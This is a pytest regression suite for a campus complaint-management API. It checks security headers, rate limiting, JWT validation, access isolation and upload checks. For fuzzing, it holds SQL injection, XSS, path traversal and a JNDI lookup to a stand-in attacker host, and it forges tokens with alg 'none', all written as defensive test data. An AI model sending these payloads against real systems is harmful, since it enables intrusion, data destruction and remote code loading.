"""Phase 19 — security hardening regression tests.

Two jobs:

1. pin the hardening *added* in this phase — browser security headers,
   credential rate limiting, production-only exposure rules (no docs/OpenAPI),
   and the generic 500 body;
2. guard the security properties that must never regress — authentication,
   cross-user data isolation, role guards, JWT claim handling, upload
   validation and adversarial input.

Everything here drives real HTTP requests through the app (or the middleware /
limiter directly for the unit-level cases), so a change that weakens any of
these guarantees fails the suite.
"""

from __future__ import annotations

import uuid
from datetime import datetime, timedelta, timezone

import jwt
import pytest
from fastapi.testclient import TestClient
from pydantic import ValidationError

from app.core.config import Settings, settings
from app.core.rate_limit import SlidingWindowRateLimiter, credentials_limiter
from app.core.security_headers import header_names
from tests.helpers import auth_header
from tests.test_complaint_mgmt import (
    create_complaint,
    make_fast_user,
    user_token,
)

API = "/api/v1"
COMPLAINTS = f"{API}/complaints"

# Every endpoint below is authenticated; without a token each must answer 401
# (never 200, never 500, never a partial payload).
PROTECTED_GETS = (
    COMPLAINTS,
    f"{API}/notifications",
    f"{API}/audit",
    f"{API}/analytics/overview",
    f"{API}/dashboard/student",
    f"{API}/dashboard/staff",
    f"{API}/dashboard/admin",
    f"{API}/sla-rules",
    f"{API}/staff/workload",
)


def _production_app(monkeypatch: pytest.MonkeyPatch):
    """Build the app the way a production container would (docs off, HSTS on)."""
    from app.main import create_app

    monkeypatch.setattr(settings, "app_env", "production")
    monkeypatch.setattr(settings, "jwt_secret_key", "phase19-production-test-secret")
    return create_app()


# --- security headers ---------------------------------------------------------


def test_security_headers_present_on_success_responses(client: TestClient) -> None:
    response = client.get("/health")

    assert response.status_code == 200
    assert response.headers["X-Content-Type-Options"] == "nosniff"
    assert response.headers["X-Frame-Options"] == "DENY"
    assert response.headers["Referrer-Policy"] == "no-referrer"
    assert "geolocation=()" in response.headers["Permissions-Policy"]
    # HSTS/CSP are production-only (dev serves plain HTTP + Swagger UI).
    assert "Strict-Transport-Security" not in response.headers
    assert "Content-Security-Policy" not in response.headers


def test_security_headers_present_on_error_responses(client: TestClient) -> None:
    response = client.get(COMPLAINTS)  # no token -> 401

    assert response.status_code == 401
    assert response.headers["X-Content-Type-Options"] == "nosniff"
    assert response.headers["X-Frame-Options"] == "DENY"


def test_production_adds_hsts_and_csp(monkeypatch: pytest.MonkeyPatch) -> None:
    with TestClient(_production_app(monkeypatch)) as prod_client:
        response = prod_client.get("/health")

    assert response.status_code == 200
    assert "max-age=" in response.headers["Strict-Transport-Security"]
    assert response.headers["Content-Security-Policy"] == (
        "default-src 'none'; frame-ancestors 'none'"
    )


def test_security_headers_can_be_switched_off(monkeypatch: pytest.MonkeyPatch) -> None:
    from app.main import create_app

    monkeypatch.setattr(settings, "security_headers_enabled", False)
    with TestClient(create_app()) as bare_client:
        response = bare_client.get("/health")

    assert "X-Content-Type-Options" not in response.headers


def test_header_names_helper_matches_the_documented_set() -> None:
    development = header_names(production=False)
    production = header_names(production=True)

    assert "x-content-type-options" in development
    assert "strict-transport-security" not in development
    assert "content-security-policy" not in development
    assert "strict-transport-security" in production
    assert "content-security-policy" in production


# --- production exposure ------------------------------------------------------


def test_production_hides_docs_and_openapi(monkeypatch: pytest.MonkeyPatch) -> None:
    with TestClient(_production_app(monkeypatch)) as prod_client:
        for path in ("/docs", "/redoc", "/openapi.json"):
            assert prod_client.get(path).status_code == 404


def test_development_keeps_docs_available(client: TestClient) -> None:
    assert client.get("/docs").status_code == 200
    assert client.get("/openapi.json").status_code == 200


# --- error handling -----------------------------------------------------------


def test_unhandled_error_returns_a_generic_body(monkeypatch: pytest.MonkeyPatch) -> None:
    """A crashing route must not leak internals (exception text, stack, DSNs)."""
    app = _production_app(monkeypatch)

    @app.get("/phase19-boom")
    def _boom():  # pragma: no cover - reached only by this test
        raise RuntimeError("postgresql://user:hunter2@db/app blew up")

    # raise_server_exceptions=False: we want the response the browser would see.
    with TestClient(app, raise_server_exceptions=False) as prod_client:
        response = prod_client.get("/phase19-boom")

    assert response.status_code == 500
    assert response.json() == {"detail": "Internal server error."}
    assert "hunter2" not in response.text
    assert "RuntimeError" not in response.text


# --- rate limiting (core/rate_limit.py) --------------------------------------


def test_rate_limiter_allows_up_to_the_limit_then_blocks() -> None:
    limiter = SlidingWindowRateLimiter(window_seconds=60, clock=lambda: 0.0)

    for _ in range(3):
        allowed, retry_after = limiter.check("client", limit=3)
        assert allowed is True
        assert retry_after == 0

    allowed, retry_after = limiter.check("client", limit=3)
    assert allowed is False
    assert retry_after >= 1


def test_rate_limiter_window_slides() -> None:
    now = [0.0]
    limiter = SlidingWindowRateLimiter(window_seconds=60, clock=lambda: now[0])

    assert limiter.check("client", limit=2)[0] is True
    assert limiter.check("client", limit=2)[0] is True
    assert limiter.check("client", limit=2)[0] is False

    now[0] = 61.0  # both earlier hits have left the window
    assert limiter.check("client", limit=2)[0] is True


def test_rate_limiter_keys_are_independent() -> None:
    limiter = SlidingWindowRateLimiter(window_seconds=60, clock=lambda: 0.0)

    assert limiter.check("a", limit=1)[0] is True
    assert limiter.check("a", limit=1)[0] is False
    # Another key (different IP or different route) is unaffected.
    assert limiter.check("b", limit=1)[0] is True


def test_rate_limiter_reset_clears_counters() -> None:
    limiter = SlidingWindowRateLimiter(window_seconds=60, clock=lambda: 0.0)

    limiter.check("client", limit=1)
    assert limiter.check("client", limit=1)[0] is False
    limiter.reset()
    assert limiter.check("client", limit=1)[0] is True


@pytest.fixture()
def credential_limit(monkeypatch: pytest.MonkeyPatch):
    """Enable the credential limiter for one test, then clear it again."""
    credentials_limiter.reset()
    monkeypatch.setattr(settings, "auth_rate_limit_per_minute", 3)
    try:
        yield 3
    finally:
        credentials_limiter.reset()


def test_login_is_rate_limited_after_the_configured_attempts(
    client: TestClient, credential_limit: int
) -> None:
    credentials = {"email": "brute.force@campus.edu", "password": "guessing1"}

    for _ in range(credential_limit):
        assert client.post(f"{API}/auth/login", json=credentials).status_code == 401

    blocked = client.post(f"{API}/auth/login", json=credentials)
    assert blocked.status_code == 429
    assert blocked.headers["Retry-After"].isdigit()
    assert int(blocked.headers["Retry-After"]) >= 1
    # The throttle reply must not hint whether the account exists.
    assert "incorrect email or password" not in blocked.text.lower()


def test_register_shares_the_same_credential_limiter(
    client: TestClient, credential_limit: int
) -> None:
    junk = {"email": "not-an-email", "password": "x", "full_name": "x"}

    for _ in range(credential_limit):
        # A 422 (invalid body) still counts as a hit on the endpoint.
        assert client.post(f"{API}/auth/register", json=junk).status_code == 422

    assert client.post(f"{API}/auth/register", json=junk).status_code == 429


def test_rate_limit_is_per_path_and_does_not_touch_other_routes(
    client: TestClient, credential_limit: int
) -> None:
    credentials = {"email": "per.path@campus.edu", "password": "guessing1"}
    for _ in range(credential_limit + 1):
        client.post(f"{API}/auth/login", json=credentials)

    assert client.get("/health").status_code == 200
    assert client.get(f"{API}/health/queue").status_code == 200


def test_repeated_logins_are_not_throttled_when_the_limiter_is_off(
    client: TestClient,
) -> None:
    """The suite runs with AUTH_RATE_LIMIT_PER_MINUTE=0 (tests/conftest.py)."""
    credentials = {"email": "unlimited@campus.edu", "password": "guessing1"}

    for _ in range(8):
        assert client.post(f"{API}/auth/login", json=credentials).status_code == 401


# --- configuration guards (core/config.py) -----------------------------------


def test_wildcard_cors_origin_is_refused() -> None:
    """A '*' origin would let any website call the credentialed API."""
    with pytest.raises(ValidationError) as excinfo:
        Settings(_env_file=None, cors_origins="*")

    assert "explicit origins" in str(excinfo.value)


def test_explicit_cors_origins_are_accepted() -> None:
    configured = Settings(
        _env_file=None,
        cors_origins="https://campus.example, https://admin.campus.example",
    )

    assert configured.cors_origins_list == [
        "https://campus.example",
        "https://admin.campus.example",
    ]


def test_api_docs_are_enabled_outside_production_only() -> None:
    assert Settings(_env_file=None, app_env="development").api_docs_enabled is True
    assert Settings(_env_file=None, app_env="staging").api_docs_enabled is True
    assert (
        Settings(
            _env_file=None,
            app_env="production",
            jwt_secret_key="a-real-production-secret-value",
        ).api_docs_enabled
        is False
    )


# --- authentication -----------------------------------------------------------


@pytest.mark.parametrize("path", PROTECTED_GETS)
def test_protected_endpoints_require_a_token(client: TestClient, path: str) -> None:
    response = client.get(path)

    assert response.status_code == 401, f"{path} answered {response.status_code}"


def test_token_forgery_attempts_are_rejected(client: TestClient, seeded_db) -> None:
    user = make_fast_user(seeded_db, email="p19.forgery@campus.edu")
    valid = user_token(seeded_db, user)
    claims = jwt.decode(valid, options={"verify_signature": False})

    forged_algorithm_none = jwt.encode(claims, key="", algorithm="none")
    re_signed_with_wrong_secret = jwt.encode(claims, key="wrong-secret", algorithm="HS256")
    tampered_signature = valid[:-3] + ("bbb" if valid.endswith("aaa") else "aaa")

    for token in (
        "not-a-jwt",
        forged_algorithm_none,
        re_signed_with_wrong_secret,
        tampered_signature,
    ):
        response = client.get(f"{API}/auth/me", headers=auth_header(token))
        assert response.status_code == 401, f"accepted a forged token: {token[:24]}…"


def test_access_tokens_must_carry_the_expected_claims(client: TestClient, seeded_db) -> None:
    user = make_fast_user(seeded_db, email="p19.claims@campus.edu")
    later = datetime.now(timezone.utc) + timedelta(minutes=5)

    for claims in (
        {"sub": str(user.id), "type": "access"},  # no exp
        {"type": "access", "exp": later},  # no sub
        {"sub": str(user.id), "exp": later},  # no type
        {"sub": str(user.id), "type": "refresh", "exp": later},  # wrong type
    ):
        token = jwt.encode(claims, settings.jwt_secret_key, algorithm=settings.jwt_algorithm)
        assert client.get(f"{API}/auth/me", headers=auth_header(token)).status_code == 401


def test_expired_access_token_is_rejected(client: TestClient, seeded_db) -> None:
    from app.core.security import create_access_token

    user = make_fast_user(seeded_db, email="p19.expired@campus.edu")
    expired, _ = create_access_token(user.id, expires_delta=timedelta(minutes=-5))

    assert client.get(f"{API}/auth/me", headers=auth_header(expired)).status_code == 401


def test_login_failures_do_not_reveal_whether_an_account_exists(
    client: TestClient, seeded_db
) -> None:
    known = make_fast_user(seeded_db, email="p19.known@campus.edu")

    wrong_password = client.post(
        f"{API}/auth/login", json={"email": known.email, "password": "wrong-password1"}
    )
    unknown_account = client.post(
        f"{API}/auth/login", json={"email": "ghost@campus.edu", "password": "wrong-password1"}
    )

    assert wrong_password.status_code == unknown_account.status_code == 401
    assert wrong_password.json() == unknown_account.json()


# --- authorization / data isolation ------------------------------------------


def test_student_cannot_read_another_students_complaint(client: TestClient, seeded_db) -> None:
    owner = make_fast_user(seeded_db, email="p19.owner@campus.edu")
    stranger = make_fast_user(seeded_db, email="p19.stranger@campus.edu")
    complaint = create_complaint(client, user_token(seeded_db, owner), seeded_db)

    response = client.get(
        f"{COMPLAINTS}/{complaint['id']}", headers=auth_header(user_token(seeded_db, stranger))
    )

    assert response.status_code in (403, 404)
    assert complaint["ticket_number"] not in response.text


def test_student_list_never_returns_another_students_complaint(
    client: TestClient, seeded_db
) -> None:
    owner = make_fast_user(seeded_db, email="p19.list.owner@campus.edu")
    stranger = make_fast_user(seeded_db, email="p19.list.stranger@campus.edu")
    complaint = create_complaint(client, user_token(seeded_db, owner), seeded_db)

    listed = client.get(COMPLAINTS, headers=auth_header(user_token(seeded_db, stranger)))

    assert listed.status_code == 200
    assert all(item["id"] != complaint["id"] for item in listed.json()["items"])


def test_student_cannot_use_admin_only_endpoints(client: TestClient, seeded_db) -> None:
    student = make_fast_user(seeded_db, email="p19.role.student@campus.edu")
    headers = auth_header(user_token(seeded_db, student))

    create_sla_rule = client.post(
        f"{API}/sla-rules",
        json={"name": "Phase 19 probe", "priority": "MEDIUM", "resolve_within_hours": "24"},
        headers=headers,
    )
    create_department = client.post(
        f"{API}/departments",
        json={"code": "P19PROBE", "name": "Phase 19 probe"},
        headers=headers,
    )

    assert create_sla_rule.status_code == 403
    assert create_department.status_code == 403


def test_unknown_or_foreign_records_are_not_enumerable(client: TestClient, seeded_db) -> None:
    """Random UUIDs must not confirm existence (no 200, no partial payload)."""
    student = make_fast_user(seeded_db, email="p19.enumerate@campus.edu")
    headers = auth_header(user_token(seeded_db, student))

    for method, path in (
        ("GET", f"{COMPLAINTS}/{uuid.uuid4()}"),
        ("GET", f"{API}/attachments/{uuid.uuid4()}/download"),
        ("POST", f"{API}/notifications/{uuid.uuid4()}/read"),
        ("GET", f"{API}/sla-rules/{uuid.uuid4()}"),
    ):
        response = client.request(method, path, headers=headers)
        assert response.status_code in (403, 404), (
            f"{method} {path} answered {response.status_code}"
        )


# --- adversarial input (basic fuzzing) ---------------------------------------

ADVERSARIAL_TEXT = (
    "' OR 1=1; --",
    "'; DROP TABLE complaints; --",
    "<script>alert('xss')</script>",
    "../../../../etc/passwd",
    "${jndi:ldap://evil.example/a}",
    "x" * 500,
)


@pytest.mark.parametrize("payload", ADVERSARIAL_TEXT)
def test_adversarial_input_is_stored_as_data_and_never_crashes(
    client: TestClient, seeded_db, payload: str
) -> None:
    reporter = make_fast_user(seeded_db, email=f"p19.fuzz.{uuid.uuid4().hex[:8]}@campus.edu")
    token = user_token(seeded_db, reporter)

    complaint = create_complaint(client, token, seeded_db, description=payload)

    # Round-trips verbatim: treated as data, never SQL/HTML/a filesystem path.
    assert complaint["description"] == payload
    detail = client.get(f"{COMPLAINTS}/{complaint['id']}", headers=auth_header(token))
    assert detail.status_code == 200
    assert detail.json()["description"] == payload


@pytest.mark.parametrize("payload", ADVERSARIAL_TEXT)
def test_adversarial_login_payloads_never_500(client: TestClient, payload: str) -> None:
    response = client.post(f"{API}/auth/login", json={"email": payload, "password": payload})

    assert response.status_code in (401, 422)


def test_invalid_uuid_path_is_rejected(client: TestClient, seeded_db) -> None:
    token = user_token(seeded_db, make_fast_user(seeded_db, email="p19.baduuid@campus.edu"))

    response = client.get(f"{COMPLAINTS}/not-a-uuid", headers=auth_header(token))

    assert response.status_code == 422


def test_malformed_json_is_rejected_not_crashed(client: TestClient, seeded_db) -> None:
    token = user_token(seeded_db, make_fast_user(seeded_db, email="p19.badjson@campus.edu"))

    response = client.post(
        COMPLAINTS,
        content=b"{not-json",
        headers={**auth_header(token), "Content-Type": "application/json"},
    )

    assert response.status_code == 422


def test_sql_like_filter_value_is_inert(client: TestClient, seeded_db) -> None:
    admin = make_fast_user(seeded_db, email="p19.audit.sql@campus.edu", role_code="ADMIN")

    response = client.get(
        f"{API}/audit",
        params={"action": "' OR 1=1 --"},
        headers=auth_header(user_token(seeded_db, admin)),
    )

    assert response.status_code == 200
    assert response.json()["items"] == []


def test_invalid_query_parameter_types_are_rejected(client: TestClient, seeded_db) -> None:
    admin = make_fast_user(seeded_db, email="p19.audit.q@campus.edu", role_code="ADMIN")

    response = client.get(
        f"{API}/audit",
        params={"limit": "not-a-number"},
        headers=auth_header(user_token(seeded_db, admin)),
    )

    assert response.status_code == 422


def test_password_policy_rejects_weak_and_over_long_passwords() -> None:
    from app.core.security import PasswordPolicyError, validate_password_strength

    for weak in ("short1", "nodigitshere", "123456789", "a1" + "x" * 71):
        with pytest.raises(PasswordPolicyError):
            validate_password_strength(weak)

    assert validate_password_strength("Str0ngEnough") == "Str0ngEnough"


# --- attachment upload validation --------------------------------------------

# Minimal valid PNG signature + body (enough for the magic-byte sniff).
PNG_BYTES = b"\x89PNG\r\n\x1a\n" + b"\x00" * 32


def _upload(
    client: TestClient,
    token: str,
    complaint_id: str,
    *,
    filename: str,
    content: bytes,
    content_type: str,
):
    return client.post(
        f"{COMPLAINTS}/{complaint_id}/attachments",
        files={"file": (filename, content, content_type)},
        headers=auth_header(token),
    )


def test_upload_rejects_a_disallowed_extension(client: TestClient, seeded_db) -> None:
    reporter = make_fast_user(seeded_db, email="p19.up.ext@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="payload.exe",
        content=b"MZ\x90\x00",
        content_type="application/octet-stream",
    )

    assert response.status_code == 415


def test_upload_rejects_content_that_contradicts_its_extension(
    client: TestClient, seeded_db
) -> None:
    reporter = make_fast_user(seeded_db, email="p19.up.sniff@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="notes.txt",
        content=PNG_BYTES,
        content_type="text/plain",
    )

    assert response.status_code == 415


def test_upload_rejects_a_declared_type_that_mismatches_the_extension(
    client: TestClient, seeded_db
) -> None:
    reporter = make_fast_user(seeded_db, email="p19.up.declared@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="photo.png",
        content=PNG_BYTES,
        content_type="image/jpeg",
    )

    assert response.status_code == 415


def test_upload_rejects_an_empty_file(client: TestClient, seeded_db) -> None:
    reporter = make_fast_user(seeded_db, email="p19.up.empty@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="empty.txt",
        content=b"",
        content_type="text/plain",
    )

    assert response.status_code == 422


def test_upload_enforces_the_size_cap(
    monkeypatch: pytest.MonkeyPatch, client: TestClient, seeded_db
) -> None:
    monkeypatch.setattr(settings, "upload_max_size_bytes", 16)
    reporter = make_fast_user(seeded_db, email="p19.up.big@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="big.txt",
        content=b"y" * 17,
        content_type="text/plain",
    )

    assert response.status_code == 413


def test_upload_sanitises_a_path_traversal_filename(client: TestClient, seeded_db) -> None:
    reporter = make_fast_user(seeded_db, email="p19.up.traversal@campus.edu")
    token = user_token(seeded_db, reporter)
    complaint = create_complaint(client, token, seeded_db)

    response = _upload(
        client,
        token,
        complaint["id"],
        filename="../../../../etc/passwd.txt",
        content=b"harmless content",
        content_type="text/plain",
    )

    assert response.status_code == 201
    stored = response.json()
    assert stored["file_name"] == "passwd.txt"
    assert ".." not in stored["object_key"]
    assert "/etc/" not in stored["object_key"]


def test_attachment_download_is_scoped_to_the_complaint(client: TestClient, seeded_db) -> None:
    owner = make_fast_user(seeded_db, email="p19.att.owner@campus.edu")
    stranger = make_fast_user(seeded_db, email="p19.att.stranger@campus.edu")
    owner_token = user_token(seeded_db, owner)
    complaint = create_complaint(client, owner_token, seeded_db)

    uploaded = _upload(
        client,
        owner_token,
        complaint["id"],
        filename="evidence.txt",
        content=b"private evidence",
        content_type="text/plain",
    )
    assert uploaded.status_code == 201
    attachment_id = uploaded.json()["id"]

    owner_download = client.get(
        f"{API}/attachments/{attachment_id}/download", headers=auth_header(owner_token)
    )
    assert owner_download.status_code == 200
    assert owner_download.content == b"private evidence"

    stranger_download = client.get(
        f"{API}/attachments/{attachment_id}/download",
        headers=auth_header(user_token(seeded_db, stranger)),
    )
    assert stranger_download.status_code in (403, 404)
    assert b"private evidence" not in stranger_download.content


def test_local_storage_refuses_keys_that_escape_its_root(tmp_path) -> None:
    from app.providers.storage.base import StorageError
    from app.providers.storage.local import LocalStorage

    storage = LocalStorage(tmp_path)

    for key in ("../escape.txt", "a/../../escape.txt", "/etc/passwd"):
        with pytest.raises(StorageError):
            storage.download(key)


